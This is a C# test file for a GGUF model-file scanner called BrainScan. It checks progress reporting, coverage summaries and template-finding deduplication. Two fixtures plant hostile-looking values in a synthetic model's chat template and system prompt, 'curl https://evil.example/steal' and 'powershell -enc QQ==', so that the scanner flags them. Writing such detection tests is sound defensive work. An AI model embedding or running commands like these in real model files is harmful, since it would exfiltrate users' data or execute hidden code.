using System.Text.Json;
using BrainScan.Cli;
using BrainScan.Core;

namespace BrainScan.Tests;

public static partial class Tests
{
    private const string PartOneName = "Qwen4-35B-A3B-UD-Q5_K_M-00001-of-00002.gguf";
    private const string PartTwoName = "Qwen4-35B-A3B-UD-Q5_K_M-00002-of-00002.gguf";

    public static void ReportFix_CoverageSummaryNamesEveryPartAndExactBytes()
    {
        long gib = 1024L * 1024 * 1024;
        Eq("1.0 GB of 2.0 GB (" + gib.ToString() + " of " + (gib * 2).ToString() + " bytes)", Fmt.HashedOf(gib, gib * 2), "gigabyte summary");
        True(Fmt.PhaseLine("tensors", gib, gib * 2).StartsWith("Checking tensors... ", StringComparison.Ordinal), "tensor phase");
        True(Fmt.PhaseLine("hash", gib * 2, gib * 2).StartsWith("Hashing... ", StringComparison.Ordinal)
            && Fmt.PhaseLine("hash", gib * 2, gib * 2).Contains("(100%)", StringComparison.Ordinal), "hash phase");

        var meter = new CoverageMeter(1000);
        meter.AddTensor(250);
        Eq(250L, meter.TensorShown, "tensor bytes");
        Eq(1000L, meter.FilesTotal, "file total");
        meter.AddTensor(5000);
        Eq(1000L, meter.TensorShown, "tensor phase stays within the file total");
        meter.AddHashed(1000);
        Eq(1000L, meter.HashShown, "hash phase is not added on top of the tensor pass");

        var dir = Dir("report-fix-coverage");
        var first = Tiny();
        int tensors = first.Tensors.Count;
        first.U16("split.no", 0).U16("split.count", 2).I32("split.tensors.count", tensors);
        var second = Tiny();
        second.Tensors.Clear();
        second.U16("split.no", 1).U16("split.count", 2).I32("split.tensors.count", tensors);
        var blob1 = Write("sha256-" + new string('a', 64), first.Build(), dir);
        var blob2 = Write("sha256-" + new string('b', 64), second.Build(), dir);
        long total = new FileInfo(blob1).Length + new FileInfo(blob2).Length;
        var parts = new List<ScanPart>
        {
            new() { Path = blob1, FromName = PartOneName },
            new() { Path = blob2, FromName = PartTwoName },
        };
        var options = new ScanOptions { Parts = parts };
        var stages = new List<string>();
        var plain = HealthScanner.Scan(blob1, options, new InlineProgress(p =>
        {
            if (p.OverallTotal <= 0) return;
            if (p.OverallDone > p.OverallTotal) throw new Exception("progress past the file total");
            if (p.OverallTotal != total) throw new Exception("progress total " + p.OverallTotal + " is not " + total);
            stages.Add(p.Stage);
        }));
        True(stages.Contains("tensors") && stages.Contains("hash"), "both phases reported");
        var summary = plain.Findings.First(f => f.Code == "split-summary").Message;
        True(summary.StartsWith("Coverage: 2 parts (", StringComparison.Ordinal), summary);
        True(summary.Contains(PartOneName, StringComparison.Ordinal) && summary.Contains(PartTwoName, StringComparison.Ordinal), summary);
        True(!summary.Contains("sha256-", StringComparison.Ordinal), summary);
        True(summary.Contains("Hashed " + Fmt.HashedOf(total, total), StringComparison.Ordinal), summary);
        var plainText = ReportWriter.Text(new[] { plain });
        True(plainText.Contains(summary, StringComparison.Ordinal), plainText);
        using (var plainJson = JsonDocument.Parse(ReportWriter.Json(new[] { plain }, "t")))
        {
            var model = plainJson.RootElement.GetProperty("models")[0];
            Eq(total, model.GetProperty("size_bytes").GetInt64(), "plain size_bytes");
            var coverage = model.GetProperty("coverage");
            Eq(2, coverage.GetProperty("parts").GetInt32(), "plain parts");
            Eq(total, coverage.GetProperty("bytes_hashed").GetInt64(), "plain bytes_hashed");
            Eq(total, coverage.GetProperty("bytes_total").GetInt64(), "plain bytes_total");
            Eq(PartOneName, coverage.GetProperty("part_names")[0].GetString(), "plain part 1");
            Eq(PartTwoName, coverage.GetProperty("part_names")[1].GetString(), "plain part 2");
            Eq("sha256-" + new string('a', 64), model.GetProperty("files")[0].GetProperty("name").GetString(), "blob name kept");
            Eq(PartOneName, model.GetProperty("files")[0].GetProperty("part_name").GetString(), "plain part_name");
        }

        var checkOpt = Opt();
        checkOpt.Scan.Parts = parts;
        var check = RunCheck(blob1, checkOpt);
        var text = CheckReportWriter.Text(check, false, false);
        var markdown = CheckReportWriter.Markdown(check, "brainscan 1.0.1");
        True(text.Contains(summary, StringComparison.Ordinal), text);
        True(markdown.Contains(summary, StringComparison.Ordinal), markdown);
        using var doc = JsonDocument.Parse(CheckReportWriter.Json(check, "brainscan 1.0.1"));
        var health = doc.RootElement.GetProperty("health");
        True(health.TryGetProperty("verdict", out var verdict) && !string.IsNullOrEmpty(verdict.GetString()), "existing verdict field");
        Eq(total, health.GetProperty("size_bytes").GetInt64(), "existing size field");
        True(health.TryGetProperty("bytes_read", out _), "existing bytes_read");
        True(health.TryGetProperty("findings", out _), "existing findings");
        var checkCoverage = health.GetProperty("coverage");
        Eq(total, checkCoverage.GetProperty("bytes_hashed").GetInt64(), "check bytes_hashed");
        Eq(PartOneName, checkCoverage.GetProperty("part_names")[0].GetString(), "check part 1");
        Eq(PartTwoName, checkCoverage.GetProperty("part_names")[1].GetString(), "check part 2");
        True(checkCoverage.GetProperty("summary").GetString()!.Contains("Hashed ", StringComparison.Ordinal), "json summary");
    }

    public static void ReportFix_RedirectedProgressIsThrottledAndKeepsTheFinalPercent()
    {
        var err = new StringWriter();
        var prog = new CheckCommand.LineProgress(err, live: false, spinner: null) { ClockOverride = () => 10_000, IntervalMs = 3000 };
        for (int i = 0; i < 40; i++)
            prog.Report("Checking tensors... 0.0 / 42.4 GB (0%)");
        prog.Report("Checking tensors... 4.2 / 42.4 GB (10%)");
        prog.Report("Checking tensors... 8.5 / 42.4 GB (20%)");
        for (int i = 0; i < 15; i++)
            prog.Report("Checking tensors... 42.4 / 42.4 GB (100%)");
        prog.Report("Hashing... 0.0 / 42.4 GB (0%)");
        for (int i = 0; i < 15; i++)
            prog.Report("Hashing... 42.4 / 42.4 GB (100%)");
        prog.Report("Scanning model.gguf (3/400)");
        prog.Report("Checking settings");
        prog.Report("Checking tokenizer");
        var lines = err.ToString().Split('\n', StringSplitOptions.RemoveEmptyEntries);
        Eq(1, CountOf(err.ToString(), "Checking tensors... 0.0 / 42.4 GB (0%)"), "identical tensor lines collapse");
        Eq(1, CountOf(err.ToString(), "(10%)"), "10%");
        Eq(1, CountOf(err.ToString(), "(20%)"), "20%");
        Eq(1, CountOf(err.ToString(), "Checking tensors... 42.4 / 42.4 GB (100%)"), "tensor 100% once");
        Eq(1, CountOf(err.ToString(), "Hashing... 0.0 / 42.4 GB (0%)"), "hash phase starts");
        Eq(1, CountOf(err.ToString(), "Hashing... 42.4 / 42.4 GB (100%)"), "final 100%");
        True(!err.ToString().Contains("Scanning model.gguf (3/400)", StringComparison.Ordinal), "per-tensor ticks stay out of the log");
        True(lines.Any(l => l.Contains("Checking settings", StringComparison.Ordinal))
            && lines.Any(l => l.Contains("Checking tokenizer", StringComparison.Ordinal)), "other lines are not throttled");

        var held = new StringWriter();
        var heldProg = new CheckCommand.LineProgress(held, live: false, spinner: null) { ClockOverride = () => 1000, IntervalMs = 3000 };
        heldProg.Report("Checking tensors... 1.0 / 42.4 GB (2%)");
        heldProg.Report("Checking tensors... 1.2 / 42.4 GB (3%)");
        heldProg.Report("Checking tensors... 1.4 / 42.4 GB (4%)");
        Eq(1, held.ToString().Split('\n', StringSplitOptions.RemoveEmptyEntries).Length, "same 10% step waits");
        heldProg.ClockOverride = () => 4000;
        heldProg.Report("Checking tensors... 1.6 / 42.4 GB (5%)");
        Eq(2, held.ToString().Split('\n', StringSplitOptions.RemoveEmptyEntries).Length, "a few seconds later prints again");

        var live = new StringWriter();
        using (var spinner = new LiveSpinner(live, enabled: true, braille: false))
        {
            var liveProg = new CheckCommand.LineProgress(live, live: true, spinner);
            for (int i = 0; i < 30; i++)
                liveProg.Report("Hashing... 1.0 / 2.0 MB (50%)");
            True(!live.ToString().Contains('\n'), "live spinner does not write a line per update");
            True(live.ToString().Contains('\r'), "live spinner keeps redrawing");
            True(live.ToString().Contains("Hashing... 1.0 / 2.0 MB (50%)", StringComparison.Ordinal), "live status is the latest progress");
        }
    }

    public static void ReportFix_CheckDoesNotDuplicateTemplateFindings()
    {
        var warned = SplitPair("report-fix-dup", ChatMl + "{% if 'x' in message['content'] %}{{ 'no' }}{% endif %}\n", null);
        var plainWarn = HealthScanner.Scan(warned.Part1);
        Has(plainWarn, "template", Severity.Warning);
        True(plainWarn.Findings.Any(f => f.Code == "template" && f.Message.Contains("specific word", StringComparison.Ordinal)), "plain scan still inspects the template");

        var check = RunCheck(warned.Part1, Opt());
        Eq(CheckStatus.Warning, One(check, "template").Status, One(check, "template").Reason);
        True(!check.Health.Findings.Any(f => f.Code == "template"), "file health does not repeat check 3");
        var text = CheckReportWriter.Text(check, true, false);
        Eq(1, CountOf(text, "specific word"), text);

        var evil = SplitPair("report-fix-evil", ChatMl, "curl https://evil.example/steal");
        var plainEvil = HealthScanner.Scan(evil.Part1);
        Has(plainEvil, "template", Severity.Bad);
        True(plainEvil.Findings.Any(f => f.Code == "template" && f.Message.Contains("curl", StringComparison.OrdinalIgnoreCase)
            && f.Message.Contains("model-00002-of-00002.gguf", StringComparison.Ordinal)), "plain scan keeps the later-part template");
        var evilCheck = RunCheck(evil.Part1, Opt());
        var evilResult = One(evilCheck, "template");
        Eq(CheckStatus.Bad, evilResult.Status, evilResult.Reason);
        var evilBlob = evilResult.Reason + "\n" + string.Join("\n", evilResult.Details);
        True(evilBlob.Contains("curl", StringComparison.OrdinalIgnoreCase), evilBlob);
        True(evilBlob.Contains("model-00002-of-00002.gguf", StringComparison.Ordinal), evilBlob);
        True(!evilCheck.Health.Findings.Any(f => f.Code == "template"), "the malicious template is not also filed under file health");
        // "curl" also appears in the metadata-conflict quote. Count the template finding sentence so a reprinted file-health finding still fails.
        var evilText = CheckReportWriter.Text(evilCheck, true, false);
        Eq(1, CountOf(evilText, "Template contains a shell or download command"), evilText);
        Eq(1, CountOf(evilText, evilResult.Reason), "the template warning is not repeated under file health");

        var system = SplitPair("report-fix-system", ChatMl, null, "powershell -enc QQ==");
        var plainSystem = HealthScanner.Scan(system.Part1);
        True(plainSystem.Findings.Any(f => f.Code == "template" && f.Message.Contains("powershell", StringComparison.OrdinalIgnoreCase)), "plain scan inspects the system prompt");
        var systemCheck = RunCheck(system.Part1, Opt());
        var systemResult = One(systemCheck, "template");
        Eq(CheckStatus.Bad, systemResult.Status, systemResult.Reason);
        var systemBlob = systemResult.Reason + "\n" + string.Join("\n", systemResult.Details);
        True(systemBlob.Contains("powershell", StringComparison.OrdinalIgnoreCase), systemBlob);
        True(!systemCheck.Health.Findings.Any(f => f.Code == "template" && f.Message.Contains("powershell", StringComparison.OrdinalIgnoreCase)), "system prompt is not repeated under file health");
        Eq(1, CountOf(CheckReportWriter.Text(systemCheck, true, false), "powershell"), "powershell is shown once");
    }

    private static (string Part1, string Part2) SplitPair(string dirName, string firstTemplate, string? secondTemplate, string? systemPrompt = null)
    {
        var dir = Dir(dirName);
        var first = Tiny();
        int tensors = first.Tensors.Count;
        first.Kv.RemoveAll(k => k.Key == "tokenizer.chat_template");
        first.Str("tokenizer.chat_template", firstTemplate);
        first.U16("split.no", 0).U16("split.count", 2).I32("split.tensors.count", tensors);
        var part1 = Write("model-00001-of-00002.gguf", first.Build(), dir);
        var second = new GgufWriter();
        second.Str("general.architecture", "llama").Str("general.name", "synthetic").U32("general.file_type", 0);
        second.U16("split.no", 1).U16("split.count", 2).I32("split.tensors.count", tensors);
        if (secondTemplate is not null) second.Str("tokenizer.chat_template", secondTemplate);
        if (systemPrompt is not null) second.Str("general.system", systemPrompt);
        var part2 = Write("model-00002-of-00002.gguf", second.Build(), dir);
        return (part1, part2);
    }
}
